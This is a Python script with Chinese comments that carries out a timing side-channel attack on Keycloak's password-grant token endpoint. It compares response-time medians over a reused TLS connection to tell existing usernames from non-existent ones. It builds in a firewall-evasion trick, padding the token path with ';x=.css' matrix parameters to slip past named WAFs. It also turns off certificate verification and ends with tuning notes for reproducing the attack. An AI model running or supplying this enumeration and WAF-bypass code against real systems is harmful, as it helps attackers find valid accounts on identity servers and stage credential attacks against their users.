#!/usr/bin/env python3
# Keycloak 公开客户端 ROPC（password grant）用户存在性计时侧信道
# 核心：同一条 TLS keep-alive 连接内交替请求，比较响应时长中位数。
#      错误文案恒为 {"error":"invalid_grant","error_description":"Invalid user credentials"}
import http.client, ssl, time, statistics, sys

HOST      = "login.example.com"    # 目标 IdP 主机（SNI 与 Host 同名）
REALM     = "master"               # 已知 realm，可从登录跳转 URL 的 /realms/<name>/ 取
CLIENT_ID = "admin-cli"            # 开放 password grant 的公开客户端
PASSWORD  = "Zz_Nonexist_Pw_9f3a"  # 固定错误口令，保证每次走失败分支
N         = 12                     # 每类样本数
COOKIE    = "security=true"        # 目标 WAF 要求的 cookie，无则留空

# 标准路径：/auth/realms/<realm>/protocol/openid-connect/token
# 若标准路径被前置 WAF（Azion/Radware）拦截，使用等价的 matrix 参数形态：
PATH = f"/auth/realms/{REALM};x=.css/protocol;x=.css/openid-connect;x=.css/token;x=.css"

def connect():
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return http.client.HTTPSConnection(HOST, 443, context=ctx, timeout=20)

def probe(conn, username):
    body = ("grant_type=password&client_id=%s&username=%s&password=%s"
            % (CLIENT_ID, username, PASSWORD))
    headers = {
        "Host": HOST,
        "Content-Type": "application/x-www-form-urlencoded",
        "Connection": "keep-alive",
        "User-Agent": "Mozilla/5.0",
    }
    if COOKIE:
        headers["Cookie"] = COOKIE
    t0 = time.perf_counter()
    conn.request("POST", PATH, body=body, headers=headers)
    r = conn.getresponse()
    payload = r.read()
    return r.status, payload, time.perf_counter() - t0

def main():
    existing = sys.argv[1] if len(sys.argv) > 1 else "admin"
    control  = sys.argv[2] if len(sys.argv) > 2 else "qq_zz_noexist_a1"

    conn = connect()
    # 预热 3 次：完成 TLS 握手与服务端首包缓存，样本不计入统计
    for _ in range(3):
        try:
            probe(conn, control)
        except Exception:
            conn.close(); conn = connect()

    te, tc = [], []
    for _ in range(N):
        for name, bucket in ((existing, te), (control, tc)):
            try:
                st, body, dt = probe(conn, name)
            except Exception:
                conn.close(); conn = connect()   # 重连后的样本噪声偏大，仅作兜底
                st, body, dt = probe(conn, name)
            if st not in (400, 401):
                print(f"[warn] {name} -> HTTP {st} body={body[:160]!r}")
            bucket.append(dt)
        time.sleep(0.3)

    me, mc = statistics.median(te), statistics.median(tc)
    print(f"{existing:35s} n={len(te):2d} min={min(te):.4f} med={me:.4f}")
    print(f"{control:35s} n={len(tc):2d} min={min(tc):.4f} med={mc:.4f}")
    print(f"delta_med = {(me - mc) * 1000:.1f} ms")
    print("VERDICT:", "EXISTS (slow cluster)" if (me - mc) > 0.030
          else "inconclusive / likely not exists")

if __name__ == "__main__":
    main()

# ---------------------------------------------------------------------------
# 复现要点（踩坑记录）
# 1) 单次短连接测时不可用：TLS 握手 + 边缘抖动 0.4~3.1s，75ms 分叉被完全淹没。
# 2) 必须 keep-alive 复用同一条连接；http.client 默认复用，但服务端关闭后需重连。
# 3) 交替顺序（存在/不存在/存在/不存在）可抵消服务端预热与网络单向漂移。
# 4) 先跑阴性对照：连续 3 个随机不存在名应全部落快簇。
# 5) 目标开启 brute-force detection 时会返回 429 或临时锁定，停止口令尝试。